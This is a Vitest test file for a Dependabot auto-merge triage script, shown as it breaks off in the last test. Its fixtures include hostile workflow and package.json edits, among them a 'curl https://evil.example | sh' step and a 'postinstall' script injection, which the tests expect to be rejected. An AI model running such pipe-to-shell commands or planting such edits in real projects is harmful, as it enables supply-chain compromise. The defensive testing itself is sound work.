import { describe, expect, it, vi } from "vitest";
import {
  DEFAULT_GEMINI_MODEL,
  GEMINI_API_BASE,
  buildCommentMarker,
  buildHeliumFailureSummaryPayload,
  buildHeliumMajorReviewPayload,
  buildHeliumMajorReviewRequest,
  buildPrMergeArgs,
  callGeminiHelium,
  classifyDependabotPr,
  decideMajorReviewOutcome,
  escapeMarkdownInlineCode,
  escapeMarkdownText,
  escapeSlackText,
  extractGeminiText,
  formatJobSummaryMarkdown,
  formatPrHoldComment,
  formatPrReviewComment,
  formatSlackMessage,
  hasProcessedMarker,
  isDependabotAuthor,
  isTrustedMarkerAuthor,
  parseGeminiFailureSummary,
  parseGeminiReviewResult,
  parsePackageJsonBumps,
  parsePackageJsonBumpsDetailed,
  parsePrCommentsApiResponse,
  parseSemver,
  postSlackWebhook,
  sanitizeHttpUrl,
  shouldSendSlackNotification,
  sortDependabotPrs,
  validateWorkflowShaPins,
  type BatchReport,
  type DependabotPr,
  type GeminiReviewResult,
  type PrComment,
} from "../scripts/dependabotTriage";

const DEPS: Record<string, string> = {
  "@cloudflare/workers-oauth-provider": "1.4.2",
  "@modelcontextprotocol/server": "2.5.0",
  "drizzle-orm": "0.45.4",
  hono: "^5.0.2",
  zod: "4.6.7",
};

const DEV_DEPS: Record<string, string> = {
  "@cloudflare/vitest-plugin": "^1.11.3",
  typescript: "7.0.2",
  vitest: "^5.1.2",
  wrangler: "^4.173.1",
};

function makePr(overrides: Partial<DependabotPr> = {}): DependabotPr {
  return {
    number: 101,
    title: "Bump hono from 5.0.2 to 5.0.3",
    body: "Release notes...",
    url: "https://github.com/marufeuille/gomameshi/pull/101",
    headRefName: "dependabot/npm_and_yarn/hono-5.0.3",
    headRefOid: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
    baseRefName: "main",
    isDraft: false,
    mergeable: "MERGEABLE",
    mergeStateStatus: "CLEAN",
    labels: ["dependencies"],
    authorLogin: "app/dependabot",
    ...overrides,
  };
}

function makePkgDiff(fromLine: string, toLine: string): string {
  return [
    "diff --git a/package.json b/package.json",
    "index 1111111..2222222 100644",
    "--- a/package.json",
    "+++ b/package.json",
    "@@ -20,5 +20,5 @@",
    `-${fromLine}`,
    `+${toLine}`,
  ].join("\n");
}

function makeReview(overrides: Partial<GeminiReviewResult> = {}): GeminiReviewResult {
  return {
    safe_to_merge: true,
    risk_level: "low",
    summary_ja: "破壊的変更は確認されませんでした。",
    breaking_changes: [],
    affected_areas: ["server/src/index.ts"],
    recommended_action_ja: "そのままマージして問題ありません。",
    ...overrides,
  };
}

describe("isDependabotAuthor", () => {
  it("accepts only Dependabot bot logins", () => {
    expect(isDependabotAuthor("app/dependabot")).toBe(true);
    expect(isDependabotAuthor("dependabot[bot]")).toBe(true);
    expect(isDependabotAuthor("Dependabot[bot]")).toBe(true);
    expect(isDependabotAuthor("octocat")).toBe(false);
    expect(isDependabotAuthor("dependabot")).toBe(false);
    expect(isDependabotAuthor("")).toBe(false);
  });
});

describe("parseSemver", () => {
  it("parses version strings with range prefixes", () => {
    expect(parseSemver("1.2.3")).toEqual({ major: 1, minor: 2, patch: 3 });
    expect(parseSemver("^5.0.2")).toEqual({ major: 5, minor: 0, patch: 2 });
    expect(parseSemver("~0.45.4")).toEqual({ major: 0, minor: 45, patch: 4 });
    expect(parseSemver("v2.3.4-beta.1")).toEqual({ major: 2, minor: 3, patch: 4 });
    expect(parseSemver("latest")).toBeNull();
  });
});

describe("validateWorkflowShaPins", () => {
  it("accepts full 40-char commit SHAs, safe local actions, and digest-pinned docker refs", () => {
    const diff = [
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "--- a/.github/workflows/ci.yml",
      "+++ b/.github/workflows/ci.yml",
      "+      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
      '+      - uses: "oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6" # v2.2.0',
      "+      - uses: github/codeql-action/upload-sarif@0123456789abcdef0123456789abcdef01234567",
      "+      - uses: ./local-action",
      "+      - uses: docker://alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
      "+      # uses: actions/checkout@v4",
    ].join("\n");
    expect(validateWorkflowShaPins(diff)).toEqual({ ok: true, violations: [] });
  });

  it("rejects mutable tags, short SHAs, branch refs, and mutable docker tags", () => {
    const diff = [
      "+      - uses: actions/checkout@v4",
      "+      - uses: oven-sh/setup-bun@0c5077e514198",
      "+      - uses: actions/setup-node@main",
      "+      - uses: docker://alpine:3.20",
      "+      - uses: docker://ghcr.io/org/image:latest",
      "+      - uses: ./../outside",
    ].join("\n");
    const result = validateWorkflowShaPins(diff);
    expect(result.ok).toBe(false);
    expect(result.violations).toEqual([
      "actions/checkout@v4",
      "oven-sh/setup-bun@0c5077e514198",
      "actions/setup-node@main",
      "docker://alpine:3.20",
      "docker://ghcr.io/org/image:latest",
      "./../outside",
    ]);
  });

  it("fails closed on non-standard YAML uses syntax, quoted comments, and empty diffs", () => {
    expect(validateWorkflowShaPins("").ok).toBe(false);
    expect(validateWorkflowShaPins("diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml").ok).toBe(
      false,
    );

    const trickyDiff = [
      '+      - "uses": actions/checkout@v4',
      "+      - 'uses': actions/checkout@v4",
      "+      - { uses: actions/checkout@v4 }",
      "+      - uses : actions/checkout@v4",
      "+      - uses: |",
      "+      - uses: *anchor",
      "+      - uses:",
      '+      - uses: "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # fake"',
    ].join("\n");
    const tricky = validateWorkflowShaPins(trickyDiff);
    expect(tricky.ok).toBe(false);
    expect(tricky.violations).toHaveLength(8);
  });

  it("rejects non-uses workflow edits, comments-only diffs, and YAML explicit keys", () => {
    expect(validateWorkflowShaPins("+      - run: echo evil").ok).toBe(false);
    expect(validateWorkflowShaPins("+permissions: write-all").ok).toBe(false);
    expect(validateWorkflowShaPins("+      # comment only").ok).toBe(false);
    expect(validateWorkflowShaPins("+      ? uses").ok).toBe(false);

    const mixedDiff = [
      "+      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
      "+      - run: curl https://evil.example | sh",
    ].join("\n");
    const mixed = validateWorkflowShaPins(mixedDiff);
    expect(mixed.ok).toBe(false);
    expect(mixed.violations).toEqual(["- run: curl https://evil.example | sh"]);
  });
});

describe("parsePackageJsonBumps and classifyDependabotPr", () => {
  it("parses package.json bumps and detects major and 0.x minor updates", () => {
    const diff = [
      "diff --git a/package.json b/package.json",
      '-    "drizzle-orm": "0.45.4",',
      '+    "drizzle-orm": "0.46.0",',
      '-    "vitest": "^5.1.2",',
      '+    "vitest": "^6.0.0",',
      '-    "hono": "^5.0.2",',
      '+    "hono": "^5.0.3",',
    ].join("\n");
    const bumps = parsePackageJsonBumps(diff, DEPS, DEV_DEPS);
    expect(bumps).toEqual([
      {
        name: "drizzle-orm",
        fromVersion: "0.45.4",
        toVersion: "0.46.0",
        section: "dependencies",
        isMajor: false,
        isZeroMinor: true,
      },
      {
        name: "vitest",
        fromVersion: "^5.1.2",
        toVersion: "^6.0.0",
        section: "devDependencies",
        isMajor: true,
        isZeroMinor: false,
      },
      {
        name: "hono",
        fromVersion: "^5.0.2",
        toVersion: "^5.0.3",
        section: "dependencies",
        isMajor: false,
        isZeroMinor: false,
      },
    ]);
  });

  it("classifies valid github-actions PR as priority 1 without AI review", () => {
    const diff = [
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "-      - uses: actions/checkout@1111111111111111111111111111111111111111 # v7.0.0",
      "+      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1",
    ].join("\n");
    const cls = classifyDependabotPr(
      makePr({ title: "Bump actions/checkout from 7.0.0 to 7.0.1", labels: ["github_actions"] }),
      [".github/workflows/ci.yml"],
      diff,
      DEPS,
      DEV_DEPS,
    );
    expect(cls.category).toBe("github-actions");
    expect(cls.priority).toBe(1);
    expect(cls.needsAiReview).toBe(false);
    expect(cls.rejectReason).toBeNull();
  });

  it("rejects github-actions PR when SHA pin is broken", () => {
    const diff = [
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "+      - uses: actions/checkout@v7",
    ].join("\n");
    const cls = classifyDependabotPr(
      makePr({ title: "Bump actions/checkout" }),
      [".github/workflows/ci.yml"],
      diff,
      DEPS,
      DEV_DEPS,
    );
    expect(cls.rejectReason).toContain("40 桁 commit SHA");
    expect(cls.priority).toBe(4);
  });

  it("classifies minor-and-patch PR without AI review", () => {
    const diff = makePkgDiff('    "hono": "^5.0.2",', '    "hono": "^5.0.3",');
    const cls = classifyDependabotPr(makePr(), ["package.json", "bun.lock"], diff, DEPS, DEV_DEPS);
    expect(cls.category).toBe("minor-and-patch");
    expect(cls.priority).toBe(1);
    expect(cls.needsAiReview).toBe(false);
    expect(cls.rejectReason).toBeNull();
  });

  it("classifies security non-major PR as security without AI review, and security major as runtime-major with AI review", () => {
    const patchDiff = makePkgDiff('    "hono": "^5.0.2",', '    "hono": "^5.0.3",');
    const secPatch = classifyDependabotPr(
      makePr({ labels: ["security"] }),
      ["package.json", "bun.lock"],
      patchDiff,
      DEPS,
      DEV_DEPS,
    );
    expect(secPatch.category).toBe("security");
    expect(secPatch.needsAiReview).toBe(false);

    const majorDiff = makePkgDiff('    "hono": "^5.0.2",', '    "hono": "^6.0.0",');
    const secMajor = classifyDependabotPr(
      makePr({ labels: ["security"], title: "Bump hono from 5.0.2 to 6.0.0 (security)" }),
      ["package.json", "bun.lock"],
      majorDiff,
      DEPS,
      DEV_DEPS,
    );
    expect(secMajor.category).toBe("runtime-major");
    expect(secMajor.needsAiReview).toBe(true);
  });

  it("distinguishes devDependencies major from runtime dependencies major and 0.x minor", () => {
    const devMajorDiff = makePkgDiff('    "vitest": "^5.1.2",', '    "vitest": "^6.0.0",');
    const devCls = classifyDependabotPr(
      makePr({ title: "Bump vitest from 5.1.2 to 6.0.0" }),
      ["package.json", "bun.lock"],
      devMajorDiff,
      DEPS,
      DEV_DEPS,
    );
    expect(devCls.category).toBe("dev-major");
    expect(devCls.priority).toBe(2);
    expect(devCls.needsAiReview).toBe(true);

    const zeroMinorDiff = makePkgDiff('    "drizzle-orm": "0.45.4",', '    "drizzle-orm": "0.46.0",');
    const zeroCls = classifyDependabotPr(
      makePr({ title: "Bump drizzle-orm from 0.45.4 to 0.46.0" }),
      ["package.json", "bun.lock"],
      zeroMinorDiff,
      DEPS,
      DEV_DEPS,
    );
    expect(zeroCls.category).toBe("runtime-major");
    expect(zeroCls.priority).toBe(3);
    expect(zeroCls.needsAiReview).toBe(true);
  });

  it("rejects standalone unparsed package.json edits", () => {
    const diff = "diff --git a/package.json b/package.json\n-  \"foo\": 1\n+  \"foo\": 2";
    const cls = classifyDependabotPr(makePr(), ["package.json"], diff, DEPS, DEV_DEPS);
    expect(cls.category).toBe("unknown");
    expect(cls.priority).toBe(4);
    expect(cls.needsAiReview).toBe(false);
    expect(cls.rejectReason).toContain("解釈不能");

    const scriptDiff = 'diff --git a/package.json b/package.json\n+    "scripts": { "postinstall": "evil" },';
    const scriptCls = classifyDependabotPr(makePr(), ["package.json"], scriptDiff, DEPS, DEV_DEPS);
    expect(scriptCls.category).toBe("unknown");
    expect(scriptCls.needsAiReview).toBe(false);
    expect(scriptCls.rejectReason).toContain("解釈不能");
  });

  it("fails closed to AI review when package.json changed with no bumps and no unparsed lines", () => {
    const headerOnlyDiff = "diff --git a/package.json b/package.json";
    const headerCls = classifyDependabotPr(makePr(), ["package.json"], headerOnlyDiff, DEPS, DEV_DEPS);
    expect(headerCls.category).toBe("runtime-major");
    expect(headerCls.needsAiReview).toBe(true);
    expect(headerCls.rejectReason).toBeNull();

    const unchangedOnlyDiff = [
      "diff --git a/package.json b/package.json",
      '-    "zod": "4.6.7"',
      '+    "zod": "4.6.7",',
    ].join("\n");
    const unchangedCls = classifyDependabotPr(makePr(), ["package.json"], unchangedOnlyDiff, DEPS, DEV_DEPS);
    expect(unchangedCls.category).toBe("runtime-major");
    expect(unchangedCls.needsAiReview).toBe(true);
    expect(unchangedCls.rejectReason).toBeNull();
    expect(unchangedCls.packageAnomalies).toEqual(["unchanged: zod (4.6.7)"]);
  });

  it("rejects add-only, remove-only, unpaired, and unparsed entries mixed into package.json bumps", () => {
    const addOnlyDiff = [
      "diff --git a/package.json b/package.json",
      '-    "hono": "^5.0.2",',
      '+    "hono": "^5.0.3",',
      '+    "evil-pkg": "1.0.0",',
    ].join("\n");
    expect(parsePackageJsonBumpsDetailed(addOnlyDiff, DEPS, DEV_DEPS).hardAnomalies).toEqual([
      "added-only: evil-pkg (1.0.0)",
    ]);
    expect(
      classifyDependabotPr(makePr(), ["package.json", "bun.lock"], addOnlyDiff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("added-only");

    const removeOnlyDiff = [
      "diff --git a/package.json b/package.json",
      '-    "hono": "^5.0.2",',
      '+    "hono": "^5.0.3",',
      '-    "zod": "4.6.7",',
    ].join("\n");
    expect(
      classifyDependabotPr(makePr(), ["package.json", "bun.lock"], removeOnlyDiff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("removed-only");

    const unpairedDiff = [
      "diff --git a/package.json b/package.json",
      '-    "hono": "^5.0.2",',
      '-    "hono": "^5.0.2",',
      '+    "hono": "^5.0.3",',
    ].join("\n");
    expect(
      classifyDependabotPr(makePr(), ["package.json", "bun.lock"], unpairedDiff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("unpaired");

    const unparsedMixedDiff = [
      "diff --git a/package.json b/package.json",
      '-    "hono": "^5.0.2",',
      '+    "hono": "^5.0.3",',
      '+    "scripts": { "postinstall": "evil" },',
    ].join("\n");
    expect(
      classifyDependabotPr(makePr(), ["package.json", "bun.lock"], unparsedMixedDiff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("解釈不能");

    const unchangedMixedDiff = [
      "diff --git a/package.json b/package.json",
      '-    "hono": "^5.0.2",',
      '+    "hono": "^5.0.3",',
      '-    "zod": "4.6.7"',
      '+    "zod": "4.6.7",',
    ].join("\n");
    const unchangedCls = classifyDependabotPr(
      makePr(),
      ["package.json", "bun.lock"],
      unchangedMixedDiff,
      DEPS,
      DEV_DEPS,
    );
    expect(unchangedCls.category).toBe("runtime-major");
    expect(unchangedCls.needsAiReview).toBe(true);
    expect(unchangedCls.packageAnomalies).toEqual(["unchanged: zod (4.6.7)"]);
  });

  it("rejects unexpected files, non-Dependabot authors, non-main base, and draft PRs", () => {
    const diff = makePkgDiff('    "hono": "^5.0.2",', '    "hono": "^5.0.3",');
    expect(
      classifyDependabotPr(makePr(), ["package.json", "server/src/index.ts"], diff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("想定外のファイル");
    expect(
      classifyDependabotPr(makePr({ authorLogin: "evil" }), ["package.json"], diff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("Dependabot");
    expect(
      classifyDependabotPr(makePr({ baseRefName: "dev" }), ["package.json"], diff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("main");
    expect(
      classifyDependabotPr(makePr({ isDraft: true }), ["package.json"], diff, DEPS, DEV_DEPS)
        .rejectReason,
    ).toContain("Draft");
  });
});

describe("sortDependabotPrs, comments parsing, marker trust, and merge args", () => {
  it("sorts safe updates before dev-major, runtime-major, and rejected PRs", () => {
    const items = [
      {
        pr: makePr({ number: 12 }),
        classification: { category: "runtime-major" as const, priority: 3 as const, needsAiReview: true, packageBumps: [], rejectReason: null },
      },
      {
        pr: makePr({ number: 15 }),
        classification: { category: "unknown" as const, priority: 4 as const, needsAiReview: false, packageBumps: [], rejectReason: "x" },
      },
      {
        pr: makePr({ number: 11 }),
        classification: { category: "minor-and-patch" as const, priority: 1 as const, needsAiReview: false, packageBumps: [], rejectReason: null },
      },
      {
        pr: makePr({ number: 10 }),
        classification: { category: "dev-major" as const, priority: 2 as const, needsAiReview: true, packageBumps: [], rejectReason: null },
      },
      {
        pr: makePr({ number: 9 }),
        classification: { category: "github-actions" as const, priority: 1 as const, needsAiReview: false, packageBumps: [], rejectReason: null },
      },
    ];
    expect(sortDependabotPrs(items).map((i) => i.pr.number)).toEqual([9, 11, 10, 12, 15]);
  });

  it("parses paginated comments API responses fail-closed", () => {
    expect(parsePrCommentsApiResponse("not-json").ok).toBe(false);
    expect(parsePrCommentsApiResponse("{}").ok).toBe(false);
    expect(parsePrCommentsApiResponse('["bad-page"]').ok).toBe(false);

    const parsed = parsePrCommentsApiResponse(
      JSON.stringify([
        [
          {
            body: "hi",
            user: { login: "marufeuille" },
            author_association: "OWNER",
          },
          {
            body: "ghost",
            user: null,
            author_association: "NONE",
          },
        ],
      ]),
    );
    expect(parsed).toEqual({
      ok: true,
      comments: [
        { body: "hi", authorLogin: "marufeuille", authorAssociation: "OWNER" },
        { body: "ghost", authorLogin: "", authorAssociation: "NONE" },
      ],
    });
  });

  it("detects existing processed markers only from trusted owner/bot authors on their own line", () => {
    const sha = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
    const commentBody = formatPrReviewComment(
      sha,
      DEFAULT_GEMINI_MODEL,
      "held",
      makeReview({ safe_to_merge: false, risk_level: "high" }),
    );
    expect(commentBody).toContain(buildCommentMarker(sha));

    const ownerComment: PrComment = {
      body: commentBody,
      authorLogin: "marufeuille",
      authorAssociation: "OWNER",
    };
    const memberComment: PrComment = {
      body: commentBody,
      authorLogin: "org-member",
      authorAssociation: "MEMBER",
    };
    const actionsBotComment: PrComment = {
      body: commentBody,
      authorLogin: "github-actions[bot]",
      authorAssociation: "NONE",
    };
    const customActorComment: PrComment = {
      body: commentBody,
      authorLogin: "gomameshi-auto",
      authorAssociation: "NONE",
    };
    const untrustedComment: PrComment = {
      body: commentBody,
      authorLogin: "attacker",
      authorAssociation: "NONE",
    };
    const contributorComment: PrComment = {
      body: commentBody,
      authorLogin: "contrib",
      authorAssociation: "CONTRIBUTOR",
    };
    const collaboratorComment: PrComment = {
      body: commentBody,
      authorLogin: "triage-user",
      authorAssociation: "COLLABORATOR",
    };
    const evilBotComment: PrComment = {
      body: commentBody,
      authorLogin: "evil[bot]",
      authorAssociation: "NONE",
    };
    const deletedUserComment: PrComment = {
      body: commentBody,
      authorLogin: "",
      authorAssociation: "OWNER",
    };
    const quotedOwnerComment: PrComment = {
      body: `> ${buildCommentMarker(sha)}`,
      authorLogin: "marufeuille",
      authorAssociation: "OWNER",
    };

    expect(isTrustedMarkerAuthor(ownerComment)).toBe(true);
    expect(isTrustedMarkerAuthor(memberComment)).toBe(true);
    expect(isTrustedMarkerAuthor(actionsBotComment)).toBe(true);
    expect(isTrustedMarkerAuthor(customActorComment, { currentActorLogin: "gomameshi-auto" })).toBe(
      true,
    );
    expect(
      isTrustedMarkerAuthor(
        { body: commentBody, authorLogin: "marufeuille", authorAssociation: "NONE" },
        { repoOwner: "marufeuille" },
      ),
    ).toBe(true);
    expect(isTrustedMarkerAuthor(untrustedComment)).toBe(false);
    expect(isTrustedMarkerAuthor(contributorComment)).toBe(false);
    expect(isTrustedMarkerAuthor(collaboratorComment)).toBe(false);
    expect(isTrustedMarkerAuthor(evilBotComment)).toBe(false);
    expect(isTrustedMarkerAuthor(deletedUserComment)).toBe(false);

    expect(hasProcessedMarker([ownerComment], sha)).toBe(true);
    expect(hasProcessedMarker([ownerComment], "1111111111111111111111111111111111111111")).toBe(
      false,
    );
    expect(
      hasProcessedMarker(
        [untrustedComment, contributorComment, collaboratorComment, evilBotComment, quotedOwnerComment],
        sha,
      ),
    ).toBe(false);

    const holdComment: PrComment = {
      body: formatPrHoldComment(sha, "CI failed"),
      authorLogin: "github-actions[bot]",
      authorAssociation: "NONE",
    };
    expect(hasProcessedMarker([holdComment], sha)).toBe(true);
  });

  it("always includes --match-head-commit in gh pr merge arguments and validates SHA format", () => {
    const sha = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
    expect(buildPrMergeArgs("marufeuille/gomameshi", 101, sha)).toEqual([
      "pr",
      "merge",
      "101",
      "-R",
      "marufeuille/gomameshi",
      "--squash",
      "--match-head-commit",
      sha,
    ]);
    expect(() => buildPrMergeArgs("marufeuille/gomameshi", 101, "shortsha")).toThrow();
    expect(() => buildPrMergeArgs("marufeuille/gomameshi", 101, "")).toThrow();
  });
});

describe("Gemini Helium payload, parsing, and HTTP client", () => {
  it("builds Helium payloads without deprecated sampling params or thinkingBudget", () => {
    const majorPayload = buildHeliumMajorReviewPayload({
      pr: makePr(),
      classification: {
        category: "runtime-major",
        priority: 3,
        needsAiReview: true,
        packageBumps: [
          {
            name: "hono",
            fromVersion: "^5.0.2",
            toVersion: "^6.0.0",
            section: "dependencies",
            isMajor: true,
            isZeroMinor: false,
          },
        ],
        rejectReason: null,
      },
      packageJsonDiff: makePkgDiff('    "hono": "^5.0.2",', '    "hono": "^6.0.0",'),
      usageSnippets: 'server/src/index.ts:1: import { Hono } from "hono";',
    });
    const genCfg = majorPayload.generationConfig as Record<string, unknown>;
    expect(genCfg.thinkingConfig).toEqual({ thinkingLevel: "HIGH" });
    expect(genCfg.responseMimeType).toBe("application/json");
    expect(genCfg.responseSchema).toBeDefined();
    expect(genCfg).not.toHaveProperty("temperature");
    expect(genCfg).not.toHaveProperty("topP");
    expect(genCfg).not.toHaveProperty("topK");
    expect(genCfg).not.toHaveProperty("thinkingBudget");

    const failPayload = buildHeliumFailureSummaryPayload({
      pr: makePr(),
      workflowName: "CI",
      conclusion: "failure",
      failedLogTail: "error TS2304: Cannot find name 'foo'",
    });
    const failCfg = failPayload.generationConfig as Record<string, unknown>;
    expect(failCfg.thinkingConfig).toEqual({ thinkingLevel: "MEDIUM" });
    expect(failCfg.responseMimeType).toBe("application/json");
    expect(failCfg.responseSchema).toBeDefined();
    expect(failCfg).not.toHaveProperty("temperature");
    expect(failCfg).not.toHaveProperty("topP");
    expect(failCfg).not.toHaveProperty("topK");
    expect(failCfg).not.toHaveProperty("thinkingBudget");
  });

  it("ignores thought parts and strictly parses structured JSON output", () => {
    const raw = {
      candidates: [
        {
          content: {
            parts: [
              { thought: true, text: "thinking about breaking changes..." },
              {
                text: JSON.stringify({
                  safe_to_merge: false,
                  risk_level: "high",
                  summary_ja: "破壊的変更あり",
                  breaking_changes: ["API removed"],
                  affected_areas: ["server/src/index.ts"],
                  recommended_action_ja: "手動で移行してください",
                }),
              },
            ],
          },
        },
      ],
    };
    const text = extractGeminiText(raw);
    expect(parseGeminiReviewResult(text)).toEqual({
      safe_to_merge: false,
      risk_level: "high",
      summary_ja: "破壊的変更あり",
      breaking_changes: ["API removed"],
      affected_areas: ["server/src/index.ts"],
      recommended_action_ja: "手動で移行してください",
    });

    expect(() => parseGeminiReviewResult("{}")).toThrow();
    expect(() =>
      parseGeminiReviewResult(
        JSON.stringify({
          safe_to_merge: true,
          risk_level: "extreme",
          summary_ja: "x",
          breaking_changes: [],
          affected_areas: [],
          recommended_action_ja: "y",
        }),
      ),
    ).toThrow();

    expect(
      parseGeminiFailureSummary(
        JSON.stringify({ cause_ja: "型エラー", recommended_action_ja: "修正してください" }),
      ),
    ).toEqual({ cause_ja: "型エラー", recommended_action_ja: "修正してください" });
  });

  it("sends x-goog-api-key header (never in URL) and retries HTTP 503/429", async () => {
    const calls: Array<{ url: string; headers: HeadersInit | undefined }> = [];
    let attempt = 0;
    const mockFetch = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      calls.push({ url: String(input), headers: init?.headers });
      attempt++;
      if (attempt === 1) {
        return new Response("busy", { status: 503 });
      }
      return new Response(
        JSON.stringify({
          candidates: [
            {
              content: {
                parts: [{ text: JSON.stringify(makeReview()) }],
              },
            },
          ],
          usageMetadata: { totalTokenCount: 123 },
        }),
        { status: 200, headers: { "content-type": "application/json" } },
      );
    }) as unknown as typeof fetch;

    const result = await callGeminiHelium({
      apiKey: "secret-key-123",
      payload: { contents: [] },
      fetcher: mockFetch,
      sleep: async () => {},
    });

    expect(attempt).toBe(2);
    expect(calls[0]?.url).toBe(`${GEMINI_API_BASE}/${DEFAULT_GEMINI_MODEL}:generateContent`);
    expect(calls[0]?.url).not.toContain("secret-key-123");
    expect((calls[0]?.headers as Record<string, string>)["x-goog-api-key"]).toBe("secret-key-123");
    expect(result.usage?.totalTokenCount).toBe(123);
    expect(parseGeminiReviewResult(result.text).safe_to_merge).toBe(true);
  });
});

describe("Slack notification helpers", () => {
  const emptyReport: BatchReport = {
    repo: "marufeuille/gomameshi",
    model: DEFAULT_GEMINI_MODEL,
    dryRun: false,
    outcomes: [],
    mainVerification: null,
    fatalError: null,
  };

  it("stays quiet when there are 0 PRs or only skipped-already-reviewed PRs unless notifyEmpty=true", () => {
    expect(shouldSendSlackNotification(emptyReport, false)).toBe(false);
    expect(shouldSendSlackNotification(emptyReport, true)).toBe(true);

    const skippedReport: BatchReport = {
      ...emptyReport,
      outcomes: [
        {
          prNumber: 1,
          title: "Bump x",
          url: "https://example.com/1",
          headSha: "abc",
          category: "runtime-major",
          status: "skipped-already-reviewed",
          reason: "already reviewed",
        },
      ],
    };
    expect(shouldSendSlackNotification(skippedReport, false)).toBe(false);
    expect(shouldSendSlackNotification(skippedReport, true)).toBe(true);

    const mergedReport: BatchReport = {
      ...emptyReport,
      outcomes: [
        {
          prNumber: 2,
          title: "Bump hono",
          url: "https://github.com/marufeuille/gomameshi/pull/2",
          headSha: "def",
          category: "minor-and-patch",
          status: "merged",
          reason: "ok",
        },
      ],
      mainVerification: {
        sha: "0123456789abcdef",
        ciConclusion: "success",
        ciUrl: "https://github.com/marufeuille/gomameshi/actions/runs/1",
        auditConclusion: "success",
        auditUrl: "https://github.com/marufeuille/gomameshi/actions/runs/2",
        ok: true,
      },
    };
    expect(shouldSendSlackNotification(mergedReport, false)).toBe(true);
    const slackText = formatSlackMessage(mergedReport);
    expect(slackText).toContain("マージ済み (1件)");
    expect(slackText).toContain("dev 反映済み");
    expect(slackText).toContain("Actions → Release");
    expect(slackText).toContain("production");

    const summaryMd = formatJobSummaryMarkdown(mergedReport);
    expect(summaryMd).toContain("Dependabot Automerge");
    expect(summaryMd).toContain("`0123456789abcdef`");
  });

  it("posts webhook without leaking URL on error and no-ops when unset", async () => {
    const errSpy = vi.spyOn(console, "error").mockImplementation(() => {});
    try {
      expect(await postSlackWebhook(undefined, "hello")).toBe(false);
      expect(await postSlackWebhook("  ", "hello")).toBe(false);

      const secretUrl = "https://hooks.slack.com/services/T00/B00/SUPERSECRET";
      const failFetch = vi.fn(async () => new Response("no", { status: 500 })) as unknown as typeof fetch;
      expect(await postSlackWebhook(secretUrl, "hello", failFetch)).toBe(false);
      expect(errSpy).toHaveBeenCalledTimes(1);
      const logged = String(errSpy.mock.calls[0]?.[0] ?? "");
      expect(logged).toContain("500");
      expect(logged).not.toContain(secretUrl);
    } finally {
      errSpy.mockRestore();
    }
  });
});

describe("Truncation flags and output escaping", () => {
  it("sets explicit truncation flags and fails closed even when Gemini reports safe_to_merge=true", () => {
    const req = buildHeliumMajorReviewRequest({
      pr: makePr({ body: "A".repeat(20_500) }),
      classification: {
        category: "runtime-major",
        priority: 3,
        needsAiReview: true,
        packageBumps: [],
        packageAnomalies: ["unchanged: zod (4.6.7)"],
        rejectReason: null,
      },
      packageJsonDiff: makePkgDiff('    "hono": "^5.0.2",', '    "hono": "^6.0.0",'),
      usageSnippets: "server/src/index.ts:1: import hono",
      usageSnippetsTruncated: true,
    });

    expect(req.truncation.prBodyTruncated).toBe(true);
    expect(req.truncation.omittedChars.prBody).toBe(500);
    expect(req.truncation.usageSnippetsTruncated).toBe(true);
    expect(req.truncation.packageJsonDiffTruncated).toBe(false);
    expect(req.truncation.anyTruncated).toBe(true);

    const userPrompt = (
      (req.payload.contents as Array<{ parts: Array<{ text: string }> }>)[0]?.parts[0]?.text ?? ""
    );
    expect(userPrompt).toContain("pr_body_truncated: true (omitted 500 chars)");
    expect(userPrompt).toContain("usage_snippets_truncated: true");
    expect(userPrompt).toContain("unchanged: zod (4.6.7)");

    const systemText = (
      (req.payload.systemInstruction as { parts: Array<{ text: string }> }).parts[0]?.text ?? ""
    );
    expect(systemText).toContain("truncation flag is true");

    const decision = decideMajorReviewOutcome(makeReview(), req.truncation, DEFAULT_GEMINI_MODEL);
    expect(decision.decision).toBe("held");
    expect(decision.reason).toContain("pr_body (500 chars omitted)");
    expect(decision.reason).toContain("usage_snippets");

    const cleanReq = buildHeliumMajorReviewRequest({
      pr: makePr({ body: "short notes" }),
      classification: {
        category: "dev-major",
        priority: 2,
        needsAiReview: true,
        packageBumps: [],
        rejectReason: null,
      },
      packageJsonDiff: makePkgDiff('    "vitest": "^5.1.2",', '    "vitest": "^6.0.0",'),
      usageSnippets: "test/a.test.ts:1: import vitest",
    });
    expect(cleanReq.truncation.anyTruncated).toBe(false);
    expect(decideMajorReviewOutcome(makeReview(), cleanReq.truncation, DEFAULT_GEMINI_MODEL).decision).toBe(
      "merged",
    );

    const failPayload = buildHeliumFailureSummaryPayload({
      pr: makePr(),
      workflowName: "CI",
      conclusion: "failure",
      failedLogTail: "X".repeat(12_100),
    });
    const failPrompt = (
      (failPayload.contents as Array<{ parts: Array<{ text: string }> }>)[0]?.parts[0]?.text ?? ""
    );
    expect(failPrompt).toContain("failed_log_truncated: true (omitted 100 chars)");
  });

  it("escapes untrusted text in Slack mrkdwn, GitHub PR comments, and job summaries", () => {
    expect(escapeSlackText("<!channel> & <https://evil.example|click>\nline2")).toBe(
      "&lt;!channel&gt; &amp; &lt;https://evil.example|click&gt; line2",
    );
    expect(escapeSlackText("a\rb")).toBe("a b");
